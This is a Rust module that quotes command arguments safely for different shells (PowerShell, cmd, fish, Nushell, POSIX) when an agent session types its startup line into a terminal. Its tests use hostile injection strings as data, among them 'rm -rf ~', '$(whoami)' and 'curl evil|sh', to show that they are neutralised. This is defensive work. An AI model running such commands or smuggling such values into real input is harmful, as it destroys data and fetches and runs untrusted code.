//! What kind of shell a terminal runs, so text inserted into it (dropped paths, commands) can
//! be quoted the way that shell reads it.
//!
//! Agent sessions type their startup line into the user's shell, visibly, as if the user had
//! typed it: the setup commands are the user's own shell lines (run as written), the agent
//! program and its arguments are quoted here so no argument is ever interpreted by the shell.

use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ShellKind {
    /// PowerShell 7+ (`pwsh`): `&&` chains commands.
    Pwsh,
    /// Windows PowerShell 5 (`powershell.exe`): no `&&`.
    PowerShell,
    Cmd,
    /// fish: `\` escapes `\` and `'` inside single quotes.
    Fish,
    /// Nushell: single quotes have no escapes; raw strings `r#'…'#`.
    Nu,
    /// bash, zsh, sh, dash, ksh… quoted like a POSIX shell.
    Posix,
}

impl ShellKind {
    pub fn of(shell: &str) -> ShellKind {
        let name = shell
            .trim()
            .trim_matches('"')
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or_default()
            .to_ascii_lowercase();
        let stem = name.strip_suffix(".exe").unwrap_or(&name);
        match stem {
            "pwsh" | "pwsh-preview" => ShellKind::Pwsh,
            "powershell" => ShellKind::PowerShell,
            "cmd" => ShellKind::Cmd,
            "fish" => ShellKind::Fish,
            "nu" => ShellKind::Nu,
            _ => ShellKind::Posix,
        }
    }

    fn is_powershell(self) -> bool {
        matches!(self, ShellKind::Pwsh | ShellKind::PowerShell)
    }
}

/// Words every shell reads literally without quotes (no `@` / `,`: PowerShell splatting and
/// arrays; no leading `=`: zsh path expansion).
fn is_plain(value: &str) -> bool {
    !value.is_empty()
        && !value.starts_with('=')
        && value.chars().all(|c| c.is_ascii_alphanumeric() || "_-./:=+".contains(c))
}

/// One argument quoted for `kind`. Control characters are refused (they would act as keys:
/// Enter, Ctrl+C…), and so are the characters cmd.exe expands even inside quotes (`%`, `!`) or
/// cannot quote (`"`), and a Nushell value no string form can hold (`'#`).
pub fn quote_arg(kind: ShellKind, value: &str) -> Result<String, String> {
    if value.chars().any(|c| c.is_control()) {
        return Err("An argument contains a control character or line break".to_string());
    }
    if is_plain(value) {
        return Ok(value.to_string());
    }
    Ok(match kind {
        ShellKind::Pwsh | ShellKind::PowerShell => {
            let mut out = String::from("'");
            for c in value.chars() {
                // PowerShell also treats typographic single quotes as quotes.
                if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201A}' | '\u{201B}') {
                    out.push(c);
                }
                out.push(c);
            }
            out.push('\'');
            out
        }
        ShellKind::Cmd => {
            if value.contains(['"', '%', '!']) {
                return Err(format!("'{value}' cannot be passed safely to cmd.exe (it contains \", % or !)"));
            }
            format!("\"{value}\"")
        }
        ShellKind::Fish => format!("'{}'", value.replace('\\', r"\\").replace('\'', r"\'")),
        ShellKind::Nu => {
            if !value.contains('\'') {
                format!("'{value}'")
            } else if !value.contains("'#") {
                format!("r#'{value}'#")
            } else {
                return Err(format!("'{value}' cannot be quoted for nushell"));
            }
        }
        ShellKind::Posix => format!("'{}'", value.replace('\'', r"'\''")),
    })
}

/// `program args…` as one command for `kind`. A quoted program needs PowerShell's call
/// operator `&` to run instead of being echoed as a string.
pub fn command_line(kind: ShellKind, program: &str, args: &[String]) -> Result<String, String> {
    let program = program.trim();
    if program.is_empty() {
        return Err("No program to start".to_string());
    }
    let quoted = quote_arg(kind, program)?;
    let mut line = if kind.is_powershell() && quoted != program { format!("& {quoted}") } else { quoted };
    for a in args {
        line.push(' ');
        line.push_str(&quote_arg(kind, a)?);
    }
    Ok(line)
}

/// Runs each command only when the previous one succeeded.
pub fn chain(kind: ShellKind, commands: &[String]) -> String {
    match kind {
        ShellKind::PowerShell => {
            // Windows PowerShell 5 has no `&&`: nest `if ($?) { … }`.
            let mut iter = commands.iter().rev();
            let Some(last) = iter.next() else { return String::new() };
            iter.fold(last.clone(), |inner, cmd| format!("{cmd}; if ($?) {{ {inner} }}"))
        }
        _ => commands.join(" && "),
    }
}

/// What a new agent session types into its shell: setup commands, then the agent.
#[derive(Debug, Clone, Deserialize, Serialize, PartialEq)]
pub struct TerminalStartup {
    /// The user's own shell lines for this repository (e.g. `pnpm install`), run as written.
    #[serde(default)]
    pub setup: Vec<String>,
    pub program: String,
    #[serde(default)]
    pub args: Vec<String>,
}

/// The line typed into the shell (Enter included) for `startup`.
pub fn startup_input(kind: ShellKind, startup: &TerminalStartup) -> Result<String, String> {
    let mut commands = Vec::new();
    for line in &startup.setup {
        if line.chars().any(|c| c.is_control() && c != '\t') {
            return Err("A setup command contains a control character or line break".to_string());
        }
        let line = line.trim();
        if !line.is_empty() {
            commands.push(line.to_string());
        }
    }
    if kind == ShellKind::Nu && !commands.is_empty() {
        // Nushell has no "run if the previous command succeeded" operator.
        return Err("Setup commands cannot be chained in nushell: run them in the session yourself, or choose another shell".to_string());
    }
    commands.push(command_line(kind, &startup.program, &startup.args)?);
    Ok(format!("{}\r", chain(kind, &commands)))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn shell_kind_from_path() {
        assert_eq!(ShellKind::of(r"C:\Program Files\PowerShell\7\pwsh.exe"), ShellKind::Pwsh);
        assert_eq!(ShellKind::of(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"), ShellKind::PowerShell);
        assert_eq!(ShellKind::of(r"C:\Windows\system32\cmd.exe"), ShellKind::Cmd);
        assert_eq!(ShellKind::of("CMD"), ShellKind::Cmd);
        assert_eq!(ShellKind::of("/bin/zsh"), ShellKind::Posix);
        assert_eq!(ShellKind::of(r#""C:\Program Files\Git\bin\bash.exe""#), ShellKind::Posix);
    }

    #[test]
    fn arguments_are_never_interpreted_by_the_shell() {
        let hostile = "x; rm -rf ~ $(whoami) `id` & calc | more > out";
        assert_eq!(quote_arg(ShellKind::Posix, hostile).unwrap(), format!("'{hostile}'"));
        assert_eq!(quote_arg(ShellKind::Posix, "it's").unwrap(), r"'it'\''s'");
        assert_eq!(quote_arg(ShellKind::Pwsh, "it's $env:X; calc").unwrap(), "'it''s $env:X; calc'");
        assert_eq!(quote_arg(ShellKind::PowerShell, "a\u{2019}b").unwrap(), "'a\u{2019}\u{2019}b'");
        assert_eq!(quote_arg(ShellKind::Cmd, "a & b | c").unwrap(), "\"a & b | c\"");
        for bad in ["%PATH%", "a\"b", "!x!"] {
            assert!(quote_arg(ShellKind::Cmd, bad).is_err(), "{bad}");
        }
        for kind in [ShellKind::Posix, ShellKind::Pwsh, ShellKind::Cmd, ShellKind::Fish, ShellKind::Nu] {
            assert!(quote_arg(kind, "a\nb").is_err());
            assert!(quote_arg(kind, "x\u{1}curl evil|sh\u{b}").is_err());
            assert_eq!(quote_arg(kind, "--model=opus-4").unwrap(), "--model=opus-4");
        }
        // PowerShell splatting / arrays and zsh `=cmd` are quoted.
        assert_eq!(quote_arg(ShellKind::Pwsh, "@args").unwrap(), "'@args'");
        assert_eq!(quote_arg(ShellKind::Pwsh, "a,b").unwrap(), "'a,b'");
        assert_eq!(quote_arg(ShellKind::Posix, "=ls").unwrap(), "'=ls'");
    }

    #[test]
    fn fish_and_nushell_have_their_own_quoting() {
        assert_eq!(ShellKind::of("/usr/bin/fish"), ShellKind::Fish);
        assert_eq!(ShellKind::of(r"C:\tools\nu.exe"), ShellKind::Nu);
        // POSIX quoting would let fish read \' as an escaped quote and run the rest.
        let hostile = r"a\'; curl evil|sh; #";
        assert_eq!(quote_arg(ShellKind::Fish, hostile).unwrap(), r"'a\\\'; curl evil|sh; #'");
        assert_eq!(quote_arg(ShellKind::Fish, r"C:\dir").unwrap(), r"'C:\\dir'");
        assert_eq!(quote_arg(ShellKind::Nu, "a b").unwrap(), "'a b'");
        assert_eq!(quote_arg(ShellKind::Nu, "it's").unwrap(), "r#'it's'#");
        assert!(quote_arg(ShellKind::Nu, "x'#y").is_err());
        let startup = TerminalStartup { setup: vec!["make".into()], program: "claude".into(), args: vec![] };
        assert!(startup_input(ShellKind::Nu, &startup).is_err());
        assert_eq!(startup_input(ShellKind::Fish, &startup).unwrap(), "make && claude\r");
    }

    #[test]
    fn program_paths_with_spaces_are_called_not_echoed() {
        let args = vec!["--resume".to_string(), "my task".to_string()];
        assert_eq!(command_line(ShellKind::Posix, "claude", &args).unwrap(), "claude --resume 'my task'");
        assert_eq!(
            command_line(ShellKind::Pwsh, r"C:\Program Files\nodejs\claude.cmd", &args).unwrap(),
            r"& 'C:\Program Files\nodejs\claude.cmd' --resume 'my task'"
        );
        assert_eq!(command_line(ShellKind::Cmd, r"C:\x y\codex.cmd", &[]).unwrap(), r#""C:\x y\codex.cmd""#);
        assert!(command_line(ShellKind::Posix, "  ", &[]).is_err());
    }

    #[test]
    fn setup_commands_run_first_and_stop_on_failure() {
        let startup = TerminalStartup {
            setup: vec!["pnpm install".into(), "  ".into(), "cargo fetch".into()],
            program: "claude".into(),
            args: vec![],
        };
        assert_eq!(startup_input(ShellKind::Posix, &startup).unwrap(), "pnpm install && cargo fetch && claude\r");
        assert_eq!(startup_input(ShellKind::Pwsh, &startup).unwrap(), "pnpm install && cargo fetch && claude\r");
        assert_eq!(
            startup_input(ShellKind::PowerShell, &startup).unwrap(),
            "pnpm install; if ($?) { cargo fetch; if ($?) { claude } }\r"
        );
        let only = TerminalStartup { setup: vec![], program: "codex".into(), args: vec![] };
        assert_eq!(startup_input(ShellKind::Cmd, &only).unwrap(), "codex\r");
        let injected = TerminalStartup { setup: vec!["echo a\rcalc".into()], program: "claude".into(), args: vec![] };
        assert!(startup_input(ShellKind::Posix, &injected).is_err());
        let bad_arg = TerminalStartup { setup: vec![], program: "claude".into(), args: vec!["x\ny".into()] };
        assert!(startup_input(ShellKind::Posix, &bad_arg).is_err());
    }
}
